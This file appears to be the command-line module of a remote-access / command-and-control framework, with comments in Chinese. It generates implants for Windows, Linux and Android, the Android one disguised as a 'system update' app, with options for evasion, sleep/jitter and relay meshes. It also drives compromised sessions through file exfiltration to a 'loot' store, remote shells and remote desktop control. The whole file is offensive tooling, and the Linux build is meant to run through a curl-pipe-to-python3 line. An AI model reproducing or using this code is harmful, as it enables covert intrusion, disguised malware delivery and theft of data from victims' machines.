# -*- coding: utf-8 -*-
"""CLI 新功能适配：构建 JSON 字段、update/profile 子命令。"""
import json
import os
import time
import urllib.parse

from .cli_common import ApiClient
from ..common.config import Config


def apply_gen_extra(spec, args):
    for key in ("endpoints", "rhythm", "mesh"):
        raw = (getattr(args, key, "") or "").strip()
        if raw:
            val = json.loads(raw)
            spec[key] = val
            if key == "mesh" and isinstance(val, dict) and val.get("relay_port"):
                spec["relay_port"] = int(val["relay_port"])
    if getattr(args, "evasion", None) is not None:
        spec["evasion"] = args.evasion == "on"
    if getattr(args, "auto_ops", None) is not None:
        spec["auto_ops"] = args.auto_ops == "on"
    if getattr(args, "auto_ops_level", None):
        spec["auto_ops_level"] = args.auto_ops_level


def _apply_reuse_build(srv, spec, rb):
    """--reuse-build：解析旧 build，把 build_id/build_token 填进 spec。"""
    rb = (rb or "").strip()
    if not rb:
        return ""
    rec = srv.store.get_build(rb.lower()) if len(rb) == 32 else None
    if rec is None:
        stem = os.path.splitext(os.path.basename(rb.replace("\\", "/")))[0]
        for b in srv.store.list_builds():
            if b.get("name") in (rb, stem):
                rec = b
                break
    if rec is None:
        raise SystemExit("[!] --reuse-build 不存在: %s" % rb)
    try:
        meta = json.loads(rec.get("meta") or "{}")
        spec["build_id"] = bytes.fromhex(str(rec.get("id") or ""))
        spec["build_token"] = bytes.fromhex(str(meta.get("build_token") or ""))
    except Exception:
        raise SystemExit("[!] 旧 build 身份信息损坏: %s" % rb)
    rid = str(rec.get("id") or "")
    spec["_reuse_id"] = rid
    return rid


def run_gen_build(srv, spec, args):
    """按 --lang 选择构建器并打印结果；供 cmd_gen 调用。"""
    lang = getattr(args, "lang", "cs")
    if lang == "apk":
        # Android 轨：javac + d8 + aapt2 + apksigner 产出签名 APK
        from .android_builder import build_apk
        spec["pkg"] = getattr(args, "pkg", None) or "com.android.systemupdate"
        spec["label"] = getattr(args, "label", None) or "系统更新"
        res = build_apk(srv, spec)
    elif lang == "linux":
        # Linux 轨：单 .py，内嵌 lzma zipapp + 自落盘 stub
        from .linux_builder import build_linux
        res = build_linux(srv, spec)
    else:
        # C# 原生轨：产物 40~50KB，目标机只需 .NET Framework（Win7 起预装）
        from .cs_builder import build_cs
        spec["icon"] = getattr(args, "icon", None) or ""
        spec["console"] = bool(getattr(args, "console", False))
        res = build_cs(srv, spec)
    print("[+] 已生成: %s" % res["path"])
    print("    大小: %d 字节 (%.2f MB)" % (res["size"], res["size"] / 1048576.0))
    print("    sha256: %s" % res["sha256"])
    print("    build_id: %s" % res["build_id"])
    print("    传输/模式: %s / %s" % (res["transport"], res["mode"]))
    if spec.get("_reuse_id"):
        print("    复用 build: %s" % spec["_reuse_id"])
    if res.get("lang") == "cs":
        print("    形态: C# 原生 exe（%d KB，目标机无需 Python，仅需 .NET Framework 4.0+）"
              % (res["size"] // 1024))
        print("    编译器: %s" % res.get("compiler", "csc.exe"))
    elif res.get("lang") == "linux":
        print("    形态: Linux 单 .py（%d KB，curl -fsSL <url> | python3 - 可跑）"
              % (res["size"] // 1024))
    elif res.get("lang") == "java":
        print("    形态: Android APK（%d KB，minSdk 21 / Android 5.0+）"
              % (res["size"] // 1024))
        print("    包名: %s   桌面名: %s" % (res.get("pkg"), res.get("label")))
    if args.relay_port:
        print("    中继端口: %d（该植入体可作为父节点）" % args.relay_port)
    return res


def cmd_profile(args):
    cfg = Config().load()
    j = ApiClient(cfg).call("/api/sessions/%s/profile" % args.session)
    print(json.dumps(j, ensure_ascii=False, indent=2))
    return 0


def cmd_update(args):
    cfg = Config().load()
    cli = ApiClient(cfg)
    body = {"session": args.session, "inband": bool(args.inband)}
    if args.payload:
        body["payload_name"] = args.payload
    if args.url_base:
        body["url_base"] = args.url_base
    j = cli.call("/api/update", "POST", body)
    uid = j.get("update_id", "")
    print("update_id=%s ticket=%s" % (uid, j.get("ticket_path", "")))
    end = time.time() + max(1, args.timeout)
    while uid and time.time() < end:
        st = cli.call("/api/update/" + uid)
        if st.get("status") == "done":
            print("done")
            return 0
        if st.get("status") == "failed":
            print("failed: %s" % st.get("error", ""))
            return 1
        time.sleep(0.5)
    print("still running / timeout")
    return 1


def cmd_config(args):
    cfg = Config().load()
    cli = ApiClient(cfg)
    base = "/api/sessions/%s/config" % args.session
    patch = {}
    if args.sleep is not None:
        patch["sleep"] = args.sleep
    if args.jitter is not None:
        patch["jitter"] = args.jitter
    if getattr(args, "kill_date", None) is not None:
        patch["kill_date"] = args.kill_date
    for key, attr in (("rhythm", "rhythm"), ("endpoints", "endpoints"),
                      ("relay_parents", "relay_parents")):
        raw = getattr(args, attr, "") or ""
        if raw.strip():
            patch[key] = json.loads(raw)
    if args.wake:
        j = cli.call("/api/sessions/%s/wake" % args.session, "POST", {})
    elif patch or getattr(args, "force_reconnect", False):
        j = cli.call(base, "PATCH", {
            "patch": patch,
            "force_reconnect": bool(getattr(args, "force_reconnect", False))})
    else:
        j = cli.call(base)
    print(json.dumps(j, ensure_ascii=False, indent=2))
    return 0


def cmd_xfer(args):
    cfg = Config().load()
    cli = ApiClient(cfg)
    if args.direction == "get":
        body = {"session": args.session, "path": args.remote, "enc": args.enc}
        save_name = ""
        if args.local:
            save_name = os.path.basename(args.local.rstrip("/\\"))
            if save_name:
                body["name"] = save_name
        j = cli.call("/api/xfer/get", "POST", body)
    else:
        j = cli.call("/api/xfer/put", "POST", {
            "session": args.session, "local_path": args.local, "remote_path": args.remote,
            "enc": args.enc})
    uid = j.get("xfer_id", "")
    print("xfer_id=%s" % uid)
    end = time.time() + max(1, args.timeout)
    while uid and time.time() < end:
        x = cli.call("/api/xfer/" + uid)
        print("%s %s/%s%s" % (x.get("state"), x.get("offset"), x.get("size"),
                              (" -> " + x["saved_path"]) if x.get("saved_path") else ""))
        if x.get("state") in ("done", "failed", "cancelled"):
            if x.get("state") == "done" and args.direction == "get" and args.local:
                name = save_name or os.path.basename(x.get("saved_path") or args.remote)
                dest = args.local
                if os.path.isdir(dest):
                    dest = os.path.join(dest, name)
                cli.download("/api/loot/" + urllib.parse.quote(name), dest)
                print("saved locally -> %s" % dest)
            return 0 if x.get("state") == "done" else 1
        time.sleep(0.5)
    return 1


def cmd_term(args):
    cfg = Config().load()
    cli = ApiClient(cfg)
    if args.action == "open":
        j = cli.call("/api/term/open", "POST", {
            "session": args.session, "shell": args.shell, "cols": 100, "rows": 30})
    elif args.action == "input":
        import base64
        data = base64.b64encode((args.data + "\n").encode("utf-8")).decode("ascii")
        j = cli.call("/api/term/input", "POST", {"stream": args.session, "data_b64": data})
    elif args.action == "close":
        j = cli.call("/api/term/close", "POST", {"stream": args.session})
    elif args.action == "status":
        j = cli.call("/api/term/" + urllib.parse.quote(args.session))
    else:
        j = cli.call("/api/term" + ("?session=" + urllib.parse.quote(args.session)
                                    if args.session else ""))
    print(json.dumps(j, ensure_ascii=False, indent=2))
    return 0


def cmd_desk(args):
    cfg = Config().load()
    cli = ApiClient(cfg)
    if args.action == "open":
        j = cli.call("/api/desk/open", "POST", {
            "session": args.session, "fps": args.fps, "quality": args.quality,
            "max_width": args.width, "input": args.input})
    elif args.action == "input":
        events = json.loads(args.events)
        j = cli.call("/api/desk/input", "POST", {"stream": args.session, "events": events})
    elif args.action == "tune":
        body = {"stream": args.session}
        if args.fps is not None: body["fps"] = args.fps
        if args.quality is not None: body["quality"] = args.quality
        if args.width is not None: body["max_width"] = args.width
        j = cli.call("/api/desk/tune", "POST", body)
    elif args.action == "close":
        j = cli.call("/api/desk/close", "POST", {"stream": args.session})
    else:
        j = cli.call("/api/desk/" + args.session)
        if isinstance(j.get("data"), str) and len(j["data"]) > 500:
            j["data"] = "<base64 %d bytes>" % len(j["data"])
    print(json.dumps(j, ensure_ascii=False, indent=2))
    return 0
